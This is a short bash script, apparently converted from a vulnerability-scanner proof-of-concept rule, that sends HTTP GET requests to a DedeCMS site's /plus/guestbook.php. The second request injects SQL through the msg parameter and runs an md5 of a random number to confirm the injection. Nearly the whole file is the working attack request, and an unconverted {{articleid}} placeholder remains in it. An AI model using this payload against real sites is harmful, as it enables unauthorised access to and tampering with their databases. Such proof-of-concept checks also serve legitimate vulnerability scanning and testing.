#!/bin/bash
# Converted from pocs\dedecms-guestbook-sqli.yml

r=$(( $RANDOM % (1000000000 - 800000000) + 800000000 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/plus/guestbook.php"

echo "Using ./bin/httpie.exe to run rule r1..."
./bin/httpie.exe GET "$1/plus/guestbook.php?action=admin&job=editok&id={{articleid}}&msg=',msg=@`'`,msg=(selecT md5($r)),email='"

echo "Using ./bin/httpie.exe to run rule r2..."
./bin/httpie.exe GET "$1/plus/guestbook.php"
